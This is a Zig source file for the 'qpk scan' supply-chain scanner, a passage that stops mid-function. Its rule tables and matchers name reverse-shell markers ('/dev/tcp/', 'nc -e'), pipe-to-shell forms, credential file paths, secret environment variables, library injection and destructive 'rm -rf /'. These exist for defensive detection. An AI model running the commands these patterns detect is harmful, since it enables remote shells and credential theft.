//! Paranoid static supply-chain security scanner for `quickpack` (`qpk scan`).
//!
//! Recursively inspects `.quickpack/` (or any target directory/file) BEFORE building,
//! `dlopen`ing, or running any downloaded weights, kernels, backends, or scripts:
//! - Uses `lstat` / `fstatat(AT_SYMLINK_NOFOLLOW)` on top-level targets and every directory entry
//!   (never trusting `d_type` alone for `DT_UNKNOWN` / symlinks)
//! - Flags symlinks (`symlink-detected`) and special files (`unexpected-special-file`: FIFO,
//!   devices, sockets) without ever following or opening them
//! - Opens regular files with `O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC` and verifies `S_IFREG` via `fstat`
//! - Validates `.safetensors` and `.gguf` headers before skipping text scan (spoofed files emit
//!   HIGH `spoofed-weight-file` and are still fully text-scanned)
//! - Flags unsafe deserialization weight formats (`.pkl`, `.pickle`, `.pt`, `.pth`, `.ckpt`, `.joblib`)
//! - Flags unexpected Mach-O (32/64/Fat32/Fat64) / ELF / PE native binaries outside anchored store dirs
//! - Scans `.git/hooks` and `.git/config` (skipping only `.git/objects`, `.git/logs`, `.git/refs`)
//! - Flags Unicode Trojan Source bidirectional control characters (U+061C, U+202A..U+202E, U+2066..U+2069)
//! - Chunk-scans text/source/build/script files (up to 64 MiB, flagging >2 MiB and embedded NULs)
//!   for network exfiltration, credential harvesting, persistence/privilege escalation, obfuscation,
//!   `DYLD_INSERT_LIBRARIES`, and unsafe subprocess/build execution.

const std = @import("std");
const builtin = @import("builtin");

const Allocator = std.mem.Allocator;

pub const ScanError = error{
    TargetNotFound,
    UnreadableTarget,
    OutOfMemory,
};

pub const Severity = enum {
    high,
    medium,

    pub fn label(self: Severity) []const u8 {
        return switch (self) {
            .high => "HIGH",
            .medium => "MED",
        };
    }
};

pub const Finding = struct {
    severity: Severity,
    path: []u8,
    line: usize, // 0 for file-level findings
    rule: []const u8,
    detail: []u8,

    pub fn deinit(self: *Finding, a: Allocator) void {
        a.free(self.path);
        a.free(self.detail);
    }
};

pub const ScanReport = struct {
    allocator: Allocator,
    files_scanned: usize = 0,
    bytes_scanned: u64 = 0,
    high_count: usize = 0,
    medium_count: usize = 0,
    findings: std.ArrayListUnmanaged(Finding) = .empty,

    pub fn init(allocator: Allocator) ScanReport {
        return .{ .allocator = allocator };
    }

    pub fn deinit(self: *ScanReport) void {
        for (self.findings.items) |*f| f.deinit(self.allocator);
        self.findings.deinit(self.allocator);
    }

    pub fn addFinding(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
    ) !void {
        const p_dup = try self.allocator.dupe(u8, path);
        errdefer self.allocator.free(p_dup);
        const d_dup = try self.allocator.dupe(u8, detail);
        errdefer self.allocator.free(d_dup);
        try self.findings.append(self.allocator, .{
            .severity = severity,
            .path = p_dup,
            .line = line,
            .rule = rule,
            .detail = d_dup,
        });
        switch (severity) {
            .high => self.high_count += 1,
            .medium => self.medium_count += 1,
        }
    }
};

const PatternRule = struct {
    needle: []const u8,
    severity: Severity,
    rule: []const u8,
    require_word_start: bool = false,
    require_word_end: bool = false,
    ignore_case: bool = true,
};

const TEXT_RULES = [_]PatternRule{
    // Network exfiltration / reverse shells (pipe-to-shell handled by `matchesPipeToShell`)
    .{ .needle = "/dev/tcp/", .severity = .high, .rule = "reverse-shell" },
    .{ .needle = "nc -e", .severity = .high, .rule = "reverse-shell", .require_word_start = true },
    .{ .needle = "curl ", .severity = .medium, .rule = "network-tool", .require_word_start = true },
    .{ .needle = "wget ", .severity = .medium, .rule = "network-tool", .require_word_start = true },
    // Credential & secret harvesting
    .{ .needle = ".ssh/id_", .severity = .high, .rule = "credential-access" },
    .{ .needle = ".aws/credentials", .severity = .high, .rule = "credential-access" },
    .{ .needle = "AWS_SECRET_ACCESS_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "OPENAI_API_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "ANTHROPIC_API_KEY", .severity = .high, .rule = "secret-env" },
    .{ .needle = "GITHUB_TOKEN", .severity = .medium, .rule = "secret-env" },
    .{ .needle = "HF_TOKEN", .severity = .medium, .rule = "secret-env" },
    .{ .needle = "find-generic-password", .severity = .high, .rule = "keychain-access" },
    // Persistence & library injection
    .{ .needle = "DYLD_INSERT_LIBRARIES", .severity = .high, .rule = "dylib-injection" },
    .{ .needle = "LD_PRELOAD", .severity = .high, .rule = "so-injection" },
    .{ .needle = "launchctl load", .severity = .high, .rule = "persistence" },
    .{ .needle = "crontab ", .severity = .high, .rule = "persistence", .require_word_start = true },
    .{ .needle = "sudo ", .severity = .high, .rule = "priv-escalation", .require_word_start = true },
    .{ .needle = "rm -rf /", .severity = .high, .rule = "destructive-rm" },
    // Obfuscation / unsafe dynamic execution (`trust_remote_code = true` handled by `matchesTrustRemoteCode`)
    .{ .needle = "base64 -d", .severity = .high, .rule = "obfuscated-payload" },
    .{ .needle = "base64 --decode", .severity = .high, .rule = "obfuscated-payload" },
    .{ .needle = "pickle.loads", .severity = .high, .rule = "unsafe-pickle" },
    .{ .needle = "torch.load(", .severity = .high, .rule = "unsafe-torch-load" },
    .{ .needle = "os.system(", .severity = .medium, .rule = "shell-exec" },
    .{ .needle = "subprocess.Popen", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.run", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.call", .severity = .medium, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "addSystemCommand", .severity = .medium, .rule = "build-exec", .require_word_start = true, .require_word_end = true },
    .{ .needle = "std.process.Child", .severity = .medium, .rule = "process-spawn", .require_word_start = true, .require_word_end = true },
};

// Dynamic source evaluation builtins. Zig has no runtime `eval`/`exec`, so only these rules are
// skipped for `.zig` sources (where `fn eval(` and `p.eval()` are ordinary identifiers).
const DYNAMIC_CODE_RULES = [_]PatternRule{
    .{ .needle = "eval(", .severity = .medium, .rule = "dynamic-eval", .require_word_start = true },
    .{ .needle = "exec(", .severity = .medium, .rule = "dynamic-exec", .require_word_start = true },
};

const UNSAFE_WEIGHT_EXTS = [_][]const u8{
    ".pkl",
    ".pickle",
    ".pt",
    ".pth",
    ".ckpt",
    ".joblib",
};

const KNOWN_TEXT_EXTS = [_][]const u8{
    ".sh",
    ".bash",
    ".zsh",
    ".py",
    ".js",
    ".ts",
    ".mjs",
    ".cjs",
    ".rb",
    ".pl",
    ".zig",
    ".zon",
    ".rs",
    ".c",
    ".h",
    ".cpp",
    ".cc",
    ".cxx",
    ".hpp",
    ".hh",
    ".hxx",
    ".m",
    ".mm",
    ".swift",
    ".metal",
    ".cmake",
    ".mk",
    ".toml",
    ".json",
    ".yaml",
    ".yml",
    ".patch",
    ".diff",
    ".md",
    ".txt",
};

const MAX_TEXT_SCAN_BYTES: u64 = 2 * 1024 * 1024; // 2 MiB threshold before emitting oversized-text-file
const MAX_CHUNK_SCAN_BYTES: u64 = 64 * 1024 * 1024; // 64 MiB chunked scan cap
const MAX_SAFETENSORS_HDR_BYTES: u64 = 128 * 1024 * 1024; // 128 MiB max valid safetensors JSON header
const CHUNK_SIZE: usize = 256 * 1024; // 256 KiB fixed chunk buffer (no fstat-size allocation OOB)
const CHUNK_OVERLAP_BYTES: usize = 256;
const MAX_SCAN_DEPTH: usize = 64;

fn isUnsafeWeightExt(path: []const u8) bool {
    for (UNSAFE_WEIGHT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn pathBasename(path: []const u8) []const u8 {
    return if (std.mem.lastIndexOfScalar(u8, path, '/')) |i| path[i + 1 ..] else path;
}

fn isCargoBuildScript(path: []const u8) bool {
    return std.ascii.eqlIgnoreCase(pathBasename(path), "build.rs");
}

fn isZigSource(path: []const u8) bool {
    return std.ascii.endsWithIgnoreCase(path, ".zig");
}

fn isCMakeFile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "CMakeLists.txt") or std.ascii.endsWithIgnoreCase(base, ".cmake");
}

fn isMakefile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "Makefile") or
        std.ascii.eqlIgnoreCase(base, "GNUmakefile") or
        std.ascii.endsWithIgnoreCase(base, ".mk");
}

fn isKnownTextExt(path: []const u8) bool {
    if (isMakefile(path) or isCMakeFile(path)) return true;
    for (KNOWN_TEXT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn isGitHookOrConfig(path: []const u8) bool {
    return std.mem.indexOf(u8, path, "/.git/hooks/") != null or
        std.mem.startsWith(u8, path, ".git/hooks/") or
        std.mem.endsWith(u8, path, "/.git/config") or
        std.mem.eql(u8, path, ".git/config");
}

fn hasDotDotSegment(path: []const u8) bool {
    var it = std.mem.splitScalar(u8, path, '/');
    while (it.next()) |seg| {
        if (std.mem.eql(u8, seg, "..")) return true;
    }
    return false;
}

/// Only allow native binaries inside anchored store-relative binary directories (never arbitrary
/// nested `/bin/` or `/plugins/` subdirectories inside downloaded packages).
pub fn isExpectedBinaryDir(path: []const u8) bool {
    var p = path;
    while (std.mem.startsWith(u8, p, "./")) {
        p = p[2..];
    }
    if (hasDotDotSegment(p)) return false;
    return std.mem.startsWith(u8, p, ".quickpack/backends/") or
        std.mem.startsWith(u8, p, ".quickpack/plugins/") or
        std.mem.startsWith(u8, p, ".quickpack/bin/") or
        std.mem.startsWith(u8, p, ".quickpack/runtime/") or
        std.mem.startsWith(u8, p, "zig-out/bin/") or
        std.mem.startsWith(u8, p, "zig-out/lib/");
}

pub fn detectNativeBinaryMagic(header: []const u8) ?[]const u8 {
    if (header.len >= 4) {
        // ELF: 0x7F 'E' 'L' 'F'
        if (header[0] == 0x7f and header[1] == 'E' and header[2] == 'L' and header[3] == 'F') return "ELF binary";
        // Mach-O 32-bit, 64-bit, Fat 32-bit, and Fat 64-bit (big & little endian)
        const m = std.mem.readInt(u32, header[0..4], .big);
        if (m == 0xFEEDFACE or m == 0xCEFAEDFE or
            m == 0xFEEDFACF or m == 0xCFFAEDFE or
            m == 0xCAFEBABE or m == 0xBEBAFECA or
            m == 0xCAFEBABF or m == 0xBFBAFECA)
        {
            return "Mach-O binary";
        }
    }
    if (header.len >= 2 and header[0] == 'M' and header[1] == 'Z') return "PE/MZ binary";
    return null;
}

/// Validate a GGUF file header: 4-byte magic `"GGUF"` and little-endian `u32` version `2` or `3`.
pub fn isValidGgufHeader(header: []const u8) bool {
    if (header.len < 8) return false;
    if (!std.mem.eql(u8, header[0..4], "GGUF")) return false;
    const version = std.mem.readInt(u32, header[4..8], .little);
    return version == 2 or version == 3;
}

/// Validate a safetensors file header: 8-byte little-endian `u64` header length `hdr_len`
/// with `2 <= hdr_len <= 128 MiB`, `8 + hdr_len <= file_size`, and leading JSON `'{'`.
pub fn isValidSafetensorsHeader(header: []const u8, file_size: u64) bool {
    if (header.len < 9 or file_size < 10) return false;
    const hdr_len = std.mem.readInt(u64, header[0..8], .little);
    if (hdr_len < 2 or hdr_len > MAX_SAFETENSORS_HDR_BYTES) return false;
    if (hdr_len > file_size - 8) return false;
    return header[8] == '{';
}

/// Detect UTF-8 encoded Unicode Trojan Source bidirectional control characters:
/// - U+061C (Arabic Letter Mark) = D8 9C
/// - U+202A..U+202E (LRE/RLE/PDF/LRO/RLO) = E2 80 AA..AE
/// - U+2066..U+2069 (LRI/RLI/FSI/PDI) = E2 81 A6..A9
pub fn hasBidiTrojanControl(bytes: []const u8) bool {
    var i: usize = 0;
    while (i < bytes.len) : (i += 1) {
        if (bytes[i] == 0xD8 and i + 1 < bytes.len and bytes[i + 1] == 0x9C) return true;
        if (bytes[i] == 0xE2 and i + 2 < bytes.len) {
            if (bytes[i + 1] == 0x80 and bytes[i + 2] >= 0xAA and bytes[i + 2] <= 0xAE) return true;
            if (bytes[i + 1] == 0x81 and bytes[i + 2] >= 0xA6 and bytes[i + 2] <= 0xA9) return true;
        }
    }
    return false;
}

fn isIdentChar(c: u8) bool {
    return std.ascii.isAlphanumeric(c) or c == '_';
}

fn startsWithIgnoreCase(haystack: []const u8, needle: []const u8) bool {
    if (haystack.len < needle.len) return false;
    return std.ascii.eqlIgnoreCase(haystack[0..needle.len], needle);
}

fn indexOfPosIgnoreCase(haystack: []const u8, start_index: usize, needle: []const u8) ?usize {
    if (needle.len == 0) return start_index;
    if (start_index + needle.len > haystack.len) return null;
    const first_lo = std.ascii.toLower(needle[0]);
    var i = start_index;
    const limit = haystack.len - needle.len;
    while (i <= limit) : (i += 1) {
        if (std.ascii.toLower(haystack[i]) == first_lo and
            std.ascii.eqlIgnoreCase(haystack[i .. i + needle.len], needle))
        {
            return i;
        }
    }
    return null;
}

/// Detect shell-pipe execution such as `| sh`, `|sh`, `| /bin/sh`, `| bash`, `| zsh`,
/// `| /usr/bin/env bash` while ignoring logical OR `||` and identifier prefixes like `| shift`.
fn matchesPipeToShell(line: []const u8) bool {
    var i: usize = 0;
    while (i < line.len) : (i += 1) {
        if (line[i] != '|') continue;
        if (i > 0 and line[i - 1] == '|') continue;
        if (i + 1 < line.len and line[i + 1] == '|') continue;

        var j = i + 1;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j >= line.len) continue;

        var rem = line[j..];
        if (startsWithIgnoreCase(rem, "/usr/local/bin/")) {
            rem = rem["/usr/local/bin/".len..];
        } else if (startsWithIgnoreCase(rem, "/usr/bin/")) {
            rem = rem["/usr/bin/".len..];
        } else if (startsWithIgnoreCase(rem, "/bin/")) {
            rem = rem["/bin/".len..];
        }

        if (startsWithIgnoreCase(rem, "env") and rem.len > 3 and (rem[3] == ' ' or rem[3] == '\t')) {
            var k: usize = 3;
            while (k < rem.len and (rem[k] == ' ' or rem[k] == '\t')) : (k += 1) {}
            rem = rem[k..];
        }

        const shells = [_][]const u8{ "bash", "zsh", "sh" };
        for (shells) |sh| {
            if (startsWithIgnoreCase(rem, sh)) {
                if (rem.len == sh.len) return true;
                const next = rem[sh.len];
                if (isIdentChar(next) or next == ',' or next == '.' or next == ':' or next == '[' or next == '(' or next == '=') continue;
                // Ignore Zig payload captures like `for (shapes) |sh| {` where `|sh|` has no piped command.
                if (next == '|') {
                    const after_bar = rem[sh.len + 1 ..];
                    if (after_bar.len == 0 or after_bar[0] == ' ' or after_bar[0] == '\t' or after_bar[0] == '{' or after_bar[0] == '\r') {
                        continue;
                    }
                }
                return true;
            }
        }
    }
    return false;
}

/// Detect `trust_remote_code=True` (with optional spaces around `=`, case-insensitive).
fn matchesTrustRemoteCode(line: []const u8) bool {
    const key = "trust_remote_code";
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '=') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (startsWithIgnoreCase(line[j..], "true")) {
                const after = j + 4;
                if (after >= line.len or !isIdentChar(line[after])) return true;
            }
        }
        pos = idx + 1;
    }
    return false;
}

fn ruleMatchesLine(line: []const u8, rule: PatternRule) bool {
    var pos: usize = 0;
    while (if (rule.ignore_case)
        indexOfPosIgnoreCase(line, pos, rule.needle)
    else
        std.mem.indexOfPos(u8, line, pos, rule.needle)) |idx|
    {
        const end = idx + rule.needle.len;
        const ok_start = !rule.require_word_start or (idx == 0 or !isIdentChar(line[idx - 1]));
        const ok_end = !rule.require_word_end or (end >= line.len or !isIdentChar(line[end]));
        if (ok_start and ok_end) return true;
        pos = idx + 1;
    }
    return false;
}

/// Detect suspicious `Command::new(...)` shell/network invocations inside Cargo `build.rs`.
fn matchesCargoHostileCommand(line: []const u8) bool {
    const key = "Command::new";
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '(') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '"') {
                const start = j + 1;
                if (std.mem.indexOfScalarPos(u8, line, start, '"')) |end| {
                    const prog = pathBasename(line[start..end]);
                    const hostile_progs = [_][]const u8{
                        "sh", "bash", "zsh", "curl", "wget", "nc", "ncat", "python", "python3", "perl", "powershell", "cmd",
                    };
                    for (hostile_progs) |hp| {
                        if (std.ascii.eqlIgnoreCase(prog, hp)) return true;
                    }
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `file(DOWNLOAD ...)` inside CMakeLists.txt / *.cmake.
fn matchesCmakeFileDownload(line: []const u8) bool {
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, "file")) |idx| {
        const ok_start = idx == 0 or !isIdentChar(line[idx - 1]);
        if (ok_start) {
            var j = idx + 4;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '(') {
                j += 1;
                while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
                if (startsWithIgnoreCase(line[j..], "DOWNLOAD")) {
                    const after = j + "DOWNLOAD".len;
                    if (after >= line.len or !isIdentChar(line[after])) return true;
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `execute_process(... curl/wget/sh ...)` or `COMMAND <curl|wget|sh|bash|...>` in CMake files.
fn matchesCmakeHostileCommand(line: []const u8) bool {
    const has_exec = indexOfPosIgnoreCase(line, 0, "execute_process") != null;
    const has_cmd = ruleMatchesLine(line, .{ .needle = "COMMAND", .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true });
    if (!has_exec and !has_cmd) return false;

    const hostile_tokens = [_][]const u8{
        "curl", "wget", "/bin/sh", "/bin/bash", "bash", "zsh", "ncat", "python", "python3", "perl", "base64",
    };
    for (hostile_tokens) |tok| {
        if (ruleMatchesLine(line, .{ .needle = tok, .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true })) {
            return true;
        }
    }
    // Match standalone `sh` token after `COMMAND` or inside `execute_process(...)`.
    if (ruleMatchesLine(line, .{ .needle = "sh", .severity = .high, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = false })) {
        return true;
    }
    return false;
}

fn scanBuildScriptLine(report: *ScanReport, path: []const u8, line_no: usize, line: []const u8, capped: []const u8) !void {
    if (isCargoBuildScript(path)) {
        if (matchesCargoHostileCommand(line)) {
            try report.addFinding(.high, path, line_no, "cargo-build-shell", capped);
        }
        const cargo_high_rules = [_]PatternRule{
            .{ .needle = "std::net::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "TcpStream", .severity = .high, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "UdpSocket", .severity = .high, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "reqwest::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "ureq::", .severity = .high, .rule = "cargo-build-network" },
            .{ .needle = "env::vars(", .severity = .high, .rule = "cargo-build-env-exfil" },
            .{ .needle = "env::vars_os(", .severity = .high, .rule = "cargo-build-env-exfil" },
        };
        for (cargo_high_rules) |rule| {
            if (ruleMatchesLine(line, rule)) {
                try report.addFinding(rule.severity, path, line_no, rule.rule, capped);
            }
        }
        if (ruleMatchesLine(line, .{ .needle = "Command::new(", .severity = .medium, .rule = "cargo-build-exec" }) or
            ruleMatchesLine(line, .{ .needle = "std::process::Command", .severity = .medium, .rule = "cargo-build-exec" }))
        {
            try report.addFinding(.medium, path, line_no, "cargo-build-exec", capped);
        }
    } else if (isCMakeFile(path)) {
        if (matchesCmakeFileDownload(line)) {
            try report.addFinding(.high, path, line_no, "cmake-download", capped);
        }
        if (matchesCmakeHostileCommand(line)) {
            try report.addFinding(.high, path, line_no, "cmake-hostile-command", capped);
        } else if (indexOfPosIgnoreCase(line, 0, "execute_process") != null) {
            try report.addFinding(.medium, path, line_no, "cmake-execute-process", capped);
        }
    } else if (isMakefile(path)) {
        const mk_rules = [_]PatternRule{
            .{ .needle = "curl ", .severity = .high, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "wget ", .severity = .high, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "bash -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/bash -c", .severity = .high, .rule = "makefile-shell-exec" },
            .{ .needle = "sh -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/sh -c", .severity = .high, .rule = "makefile-shell-exec" },
            .{ .needle = "zsh -c", .severity = .high, .rule = "makefile-shell-exec", .require_word_start = true },
        };
        for (mk_rules) |rule| {
            if (ruleMatchesLine(line, rule)) {
                try report.addFinding(rule.severity, path, line_no, rule.rule, capped);
            }
        }
    }
}

fn scanLine(report: *ScanReport, path: []const u8, line_no: usize, line: []const u8) !void {
    const snippet = std.mem.trim(u8, line, " \t\r");
    const capped = snippet[0..@min(snippet.len, 120)];

    if (matchesPipeToShell(line)) {
        try report.addFinding(.high, path, line_no, "pipe-to-shell", capped);
    }
    if (matchesTrustRemoteCode(line)) {
        try report.addFinding(.high, path, line_no, "remote-code-exec", capped);
    }
    for (TEXT_RULES) |rule| {
        if (ruleMatchesLine(line, rule)) {
            try report.addFinding(rule.severity, path, line_no, rule.rule, capped);
        }
    }
    if (!isZigSource(path)) {
        for (DYNAMIC_CODE_RULES) |rule| {
            if (ruleMatchesLine(line, rule)) {
                try report.addFinding(rule.severity, path, line_no, rule.rule, capped);
            }
        }
    }
    try scanBuildScriptLine(report, path, line_no, line, capped);
}

/// Scan an in-memory buffer for paranoid supply-chain rules (also used by unit tests).
pub fn scanTextBuffer(report: *ScanReport, path: []const u8, content: []const u8) !void {
    if (hasBidiTrojanControl(content)) {
        try report.addFinding(.high, path, 0, "trojan-bidi-unicode", "contains hidden bidirectional Unicode control characters");
    }
    var line_no: usize = 0;
    var it = std.mem.splitScalar(u8, content, '\n');
    while (it.next()) |line| {
        line_no += 1;
        try scanLine(report, path, line_no, line);
    }
}

fn isProbablyBinary(buf: []const u8) bool {
    const check_len = @min(buf.len, 512);
    for (buf[0..check_len]) |b| {
        if (b == 0) return true;
    }
    return false;
}

const StatInfo = struct {
    mode: u32,
    size: u64,
};

const StatResult = union(enum) {
    ok: StatInfo,
    not_found,
    unreadable,
};

fn lstatPathZ(path_z: [*:0]const u8) StatResult {
    if (builtin.os.tag == .linux) {
        var stx: std.os.linux.Statx = undefined;
        const rc = std.os.linux.statx(
            std.os.linux.AT.FDCWD,
            path_z,
            std.os.linux.AT.SYMLINK_NOFOLLOW,
            .{ .TYPE = true, .SIZE = true },
            &stx,
        );
        return switch (std.os.linux.errno(rc)) {
            .SUCCESS => .{ .ok = .{ .mode = stx.mode, .size = stx.size } },
            .NOENT, .NOTDIR => .not_found,
            else => .unreadable,
        };
    } else {
        var st: std.c.Stat = undefined;
        const rc = std.c.fstatat(std.posix.AT.FDCWD, path_z, &st, std.c.AT.SYMLINK_NOFOLLOW);
        return switch (std.posix.errno(rc)) {
            .SUCCESS => .{ .ok = .{
                .mode = @intCast(st.mode),
                .size = if (st.size > 0) @intCast(st.size) else 0,
            } },
            .NOENT, .NOTDIR => .not_found,
            else => .unreadable,
        };
    }
}

fn fstatFd(fd: std.posix.fd_t) ?StatInfo {
    if (builtin.os.tag == .linux) {
        var stx: std.os.linux.Statx = undefined;
        const rc = std.os.linux.statx(
            fd,
            "",
            std.os.linux.AT.EMPTY_PATH,
            .{ .TYPE = true, .SIZE = true },
            &stx,
        );
        if (std.os.linux.errno(rc) != .SUCCESS) return null;
        return .{ .mode = stx.mode, .size = stx.size };
    } else {
        var st: std.c.Stat = undefined;
        if (std.c.fstat(fd, &st) != 0) return null;
        return .{
            .mode = @intCast(st.mode),
            .size = if (st.size > 0) @intCast(st.size) else 0,
        };
    }
}

const ReadResult = struct {
    n: usize,
    eof: bool,
    failed: bool,
};

fn readChunk(fd: std.posix.fd_t, dst: []u8) ReadResult {
    var total: usize = 0;
    while (total < dst.len) {
        const nr = std.posix.read(fd, dst[total..]) catch {
            return .{ .n = total, .eof = false, .failed = true };
        };
        if (nr == 0) {
            return .{ .n = total, .eof = true, .failed = false };
        }
        total += nr;
    }
    return .{ .n = total, .eof = false, .failed = false };
}

fn trimTrailingSlashes(path: []const u8) []const u8 {
    var end = path.len;
    while (end > 1 and path[end - 1] == '/') : (end -= 1) {}
    return path[0..end];
}

fn specialFileLabel(ftype: u32) []const u8 {
    return switch (ftype) {
        std.c.S.IFIFO => "FIFO/named pipe inside scanned path",
        std.c.S.IFCHR => "character device inside scanned path",
        std.c.S.IFBLK => "block device inside scanned path",
        std.c.S.IFSOCK => "Unix socket inside scanned path",
        else => "unexpected special file inside scanned path",
    };
}

fn scanSingleFile(allocator: Allocator, report: *ScanReport, path: []const u8, is_top_level: bool) ScanError!void {
    if (isUnsafeWeightExt(path)) {
        try report.addFinding(.high, path, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    const path_z = try allocator.dupeSentinel(u8, path, 0);
    defer allocator.free(path_z);

    const fd = std.posix.openatZ(
        std.posix.AT.FDCWD,
        path_z.ptr,
        .{ .ACCMODE = .RDONLY, .NOFOLLOW = true, .NONBLOCK = true, .CLOEXEC = true },
        0,
    ) catch |err| {
        if (is_top_level) {
            return switch (err) {
                error.FileNotFound, error.NotDir => error.TargetNotFound,
                else => error.UnreadableTarget,
            };
        }
        if (err == error.SymLinkLoop) {
            try report.addFinding(.high, path, 0, "symlink-detected", "symlink detected on open (O_NOFOLLOW)");
        } else {
            try report.addFinding(.high, path, 0, "unreadable-file", "failed to open file for scanning");
        }
        return;
    };
    defer _ = std.c.close(fd);

    const st = fstatFd(fd) orelse {
        if (is_top_level) return error.UnreadableTarget;
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to fstat opened file");
        return;
    };
    const ftype = st.mode & std.c.S.IFMT;
    if (ftype != std.c.S.IFREG) {
        if (ftype == std.c.S.IFLNK) {
            try report.addFinding(.high, path, 0, "symlink-detected", "symlink detected via fstat");
        } else {
            try report.addFinding(.high, path, 0, "unexpected-special-file", specialFileLabel(ftype));
        }
        return;
    }

    // Only count the file once successfully opened and verified as S_IFREG.
    report.files_scanned += 1;

    // Use a fixed-size chunk buffer (never allocate from `st.size`, preventing fstat-vs-read OOB).
    const buf = try allocator.alloc(u8, CHUNK_SIZE);
    defer allocator.free(buf);

    const first = readChunk(fd, buf);
    if (first.failed) {
        if (is_top_level and first.n == 0) return error.UnreadableTarget;
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to read file");
        return;
    }
    if (first.n == 0) return;

    const first_slice = buf[0..first.n];

    if (detectNativeBinaryMagic(first_slice)) |kind| {
        report.bytes_scanned +|= st.size;
        if (!isExpectedBinaryDir(path)) {
            try report.addFinding(.high, path, 0, "unexpected-native-binary", kind);
        }
        return;
    }

    // Validate `.gguf` and `.safetensors` headers strictly before skipping text scan.
    var spoofed_weight = false;
    if (std.ascii.endsWithIgnoreCase(path, ".gguf")) {
        if (isValidGgufHeader(first_slice)) {
            report.bytes_scanned +|= st.size;
            return;
        }
        spoofed_weight = true;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .gguf magic/version header; scanning file contents as text");
    } else if (std.ascii.endsWithIgnoreCase(path, ".safetensors")) {
        if (isValidSafetensorsHeader(first_slice, st.size)) {
            report.bytes_scanned +|= st.size;
            return;
        }
        spoofed_weight = true;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .safetensors header length or JSON prefix; scanning file contents as text");
    }

    // Skip verified binary image formats (GIF/PNG/JPEG/WebP) with strict magic header validation
    // so spoofed scripts named `.gif`/`.png` are still scanned as text.
    const is_valid_image =
        (std.ascii.endsWithIgnoreCase(path, ".gif") and first_slice.len >= 6 and (std.mem.eql(u8, first_slice[0..6], "GIF87a") or std.mem.eql(u8, first_slice[0..6], "GIF89a"))) or
        (std.ascii.endsWithIgnoreCase(path, ".png") and first_slice.len >= 8 and std.mem.eql(u8, first_slice[0..8], "\x89PNG\r\n\x1a\n")) or
        ((std.ascii.endsWithIgnoreCase(path, ".jpg") or std.ascii.endsWithIgnoreCase(path, ".jpeg")) and first_slice.len >= 3 and first_slice[0] == 0xff and first_slice[1] == 0xd8 and first_slice[2] == 0xff) or
        (std.ascii.endsWithIgnoreCase(path, ".webp") and first_slice.len >= 12 and std.mem.eql(u8, first_slice[0..4], "RIFF") and std.mem.eql(u8, first_slice[8..12], "WEBP"));
    if (is_valid_image) {
        report.bytes_scanned +|= st.size;
        return;
    }

    const is_known_text = isKnownTextExt(path);
    const has_shebang = first.n >= 2 and first_slice[0] == '#' and first_slice[1] == '!';
    const force_text_scan = is_known_text or has_shebang or isGitHookOrConfig(path) or spoofed_weight;

    if (!force_text_scan and isProbablyBinary(first_slice)) {
        report.bytes_scanned +|= st.size;
        return;
    }

    // Chunked streaming text scan with line-boundary preservation and 256 B overlap for giant lines.
    var data_len: usize = first.n;
    var is_eof = first.eof;
    var total_read: u64 = first.n;
    var line_no: usize = 0;
    var emitted_bidi = false;
    var emitted_nul = false;
    var emitted_oversized = false;

    while (true) {
        if (!emitted_oversized and total_read > MAX_TEXT_SCAN_BYTES) {
            try report.addFinding(.medium, path, 0, "oversized-text-file", "text/script file exceeds 2 MiB; scanning in chunks up to 64 MiB");
            emitted_oversized = true;
        }

        const data = buf[0..data_len];
        if (!emitted_bidi and hasBidiTrojanControl(data)) {
